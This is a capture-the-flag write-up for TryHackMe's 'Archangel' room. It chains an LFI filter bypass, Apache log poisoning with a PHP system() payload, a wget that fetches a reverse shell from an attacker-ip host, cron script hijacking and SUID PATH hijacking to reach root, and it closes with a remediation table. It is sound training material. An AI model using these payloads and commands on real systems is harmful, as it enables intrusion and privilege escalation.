# TryHackMe — Archangel

**Platform:** TryHackMe
**Difficulty:** Medium
**OS:** Linux (Ubuntu)
**Hostname:** `mafialive.thm`
**Skills:** Virtual host discovery, directory brute-forcing, LFI filter bypass, `php://filter` source disclosure, LFI-to-RCE via log poisoning, cron job hijacking (horizontal privilege escalation), `$PATH` hijacking via a SUID binary (vertical privilege escalation)

> This writeup omits full flag values, keeping the method visible without handing over the room's answers directly.

## Summary

Archangel is a medium-rated Linux room with a genuinely long, multi-stage chain, spanning four distinct flags. A hidden development/testing PHP script is vulnerable to Local File Inclusion, protected by a naive filter that's bypassed with simple path manipulation. That LFI is escalated to full remote code execution via Apache access log poisoning. Lateral/horizontal movement to a second user is achieved by hijacking a writable, cron-scheduled script to plant an SSH key. Final privilege escalation to root abuses a classic `$PATH`-hijacking flaw in a SUID backup binary that calls `cp` without specifying its full path.

## Enumeration

### Nmap / Rustscan

```
22/tcp open  ssh
80/tcp open  http
```

### Virtual Host Discovery

Browsing the default site revealed a support email address, `support@mafialive.thm`, disclosing a hostname. This was added to `/etc/hosts`:

```bash
echo "10.10.185.194 mafialive.thm" | sudo tee -a /etc/hosts
```

*(Flag 1 was obtained for correctly identifying the hostname.)*

### Directory Brute-Forcing

```bash
dirsearch -u http://mafialive.thm -e txt,html,php -w /usr/share/wordlists/dirb/common.txt -t64 -f
```

This revealed `robots.txt`, which in turn pointed toward a development/testing script:

```
/development_testing/test.php
```

## Initial Access

### LFI Discovery and Source Disclosure via `php://filter`

`test.php` accepted a `view` parameter, consistent with a Local File Inclusion vulnerability, but attempting to read its own source directly returned garbled/executed output rather than the source code — a sign of an LFI with some protective filtering in place. Using PHP's **`php://filter`** wrapper to base64-encode the target file before inclusion bypassed this, since the file is returned as encoded text rather than being executed:

```bash
curl -s "http://mafialive.thm/test.php?view=php://filter/convert.base64-encode/resource=/var/www/html/development_testing/test.php"
```

Decoding the returned base64 revealed the script's full source, including a second flag embedded directly in a comment, and — critically — the filtering logic itself:

```php
function containsStr($str, $substr) {
    return strpos($str, $substr) !== false;
}
if (isset($_GET["view"])) {
    if (!containsStr($_GET['view'], '../..') && containsStr($_GET['view'], '/var/www/html/development_testing')) {
        include $_GET['view'];
    } else {
        echo 'Sorry, Thats not allowed';
    }
}
```

### Bypassing the LFI Filter

The filter blocks any request containing the literal substring `../..`, while still requiring the path to contain `/var/www/html/development_testing` somewhere. Both conditions are trivially bypassable:

- Breaking up the double-dot sequence (e.g. `.././` repeated) avoids the literal `../..` substring check while still traversing directories.
- The required substring can appear **anywhere** in the path, including after the traversal sequences — it doesn't need to be the actual target location.

### LFI-to-RCE via Apache Log Poisoning

Since the webroot's Apache access log is itself a regular file, and its content includes attacker-controllable fields (like the `User-Agent` header) verbatim, it can be "poisoned" with a PHP payload and then included via the LFI to execute it. A malicious `User-Agent` was set:

```http
GET /test.php?view=/var/www/html/development_testing/.././.././../log/apache2/access.log HTTP/1.1
Host: mafialive.thm
User-Agent: <?php system($_GET['cmd']); ?>
```

With the payload now logged (and thus included/executed by the vulnerable script), a `cmd` parameter was appended to fetch a full PHP reverse shell, staged on a local Python web server:

```bash
python3 -m http.server 4444
```

```
GET /test.php?view=/var/www/html/development_testing/.././.././../log/apache2/access.log&cmd=wget http://<attacker-ip>:4444/php-rev.php
```

A listener was started to catch the shell:

```bash
nc -lnvp 1234
```

Visiting `http://mafialive.thm/php-rev.php` directly triggered the fetched reverse shell, returning a connection on the listener. *(This completed the third flag, for achieving LFI-to-RCE.)*

## Lateral Movement — Horizontal Privilege Escalation

Checking the system-wide crontab:

```bash
cat /etc/crontab
```

revealed a script, `helloworld.sh`, set to run every minute. It was writable, so its content was replaced to append the attacker's public SSH key to the target user's `authorized_keys` file. After the next scheduled run, SSH access was obtained directly as the second user, completing the fourth flag (horizontal privilege escalation via cron).

## Privilege Escalation — Vertical (Root)

As the `archangel` user, a directory named `secret` contained a SUID binary, `backup`:

```bash
file backup
```

```
backup: setuid ELF 64-bit LSB shared object, ...
```

Examining its embedded strings revealed it internally calls `cp` **without specifying its full path**:

```bash
strings backup
```

```
cp /home/user/archangel/myfiles/* /opt/backupfiles
```

### `$PATH` Hijacking

Since the binary calls `cp` by name rather than by full path (e.g. `/bin/cp`), and runs with the SUID bit (executing with the file owner's — root's — privileges), a malicious `cp` placed earlier in the `$PATH` than the real one will be executed instead:

```bash
cat > cp << 'EOF'
#!/bin/bash
/bin/bash -i
EOF
chmod +x cp
export PATH=/home/archangel/secret:$PATH
```

Running the SUID binary then invoked the attacker's fake `cp`, spawning an interactive shell with root's effective privileges:

```bash
./backup
id
```

```
uid=0(root) gid=0(root) groups=0(root),1001(archangel)
```

`root.txt` was retrieved from `/root/root.txt`, confirming full compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Weak LFI filter (blacklist-based substring checks) | The application tried to block directory traversal with a naive substring blacklist (`../..`), which is trivially bypassed | Never use blacklist-based filtering for path validation; use an allow-list of specific, known-safe file paths, and canonicalize (`realpath()`) user input before comparing it against any expected base directory |
| `php://filter` source disclosure | PHP's filter wrappers allowed bypassing the application's intended "no code execution on read" behavior | Restrict which `include`/`require` wrappers are permitted (`allow_url_include = Off`, and ideally avoid including user-controlled paths at all) |
| LFI-to-RCE via log poisoning | Apache logs, containing attacker-controlled header content, were includable and thus executable via the LFI | Restrict log file permissions so the web server user/PHP process cannot read its own access logs; more fundamentally, eliminate the underlying LFI |
| Writable, cron-scheduled script | `helloworld.sh` ran on a fixed schedule as another user but was writable by a lower-privileged account | Apply strict file permissions on any script executed by cron, readable/writable only by the owning account |
| SUID binary calling `cp` without a full path | `backup`'s SUID bit combined with an unqualified `cp` call allowed `$PATH` hijacking | Always use fully-qualified paths for any command invoked from a SUID/SGID binary; avoid relying on the inherited `$PATH` entirely, or explicitly sanitize it within the binary itself |

## Tools Used

- `rustscan` / `nmap` — port/service scanning
- `dirsearch` — directory brute-forcing
- `curl` — `php://filter` source disclosure
- Burp Suite / manual HTTP requests — log poisoning payload delivery
- Python's built-in HTTP server — reverse shell payload staging
- `netcat` — reverse shell listener
- Cron job hijacking — horizontal privilege escalation
- `$PATH` hijacking against a SUID binary — vertical privilege escalation to root
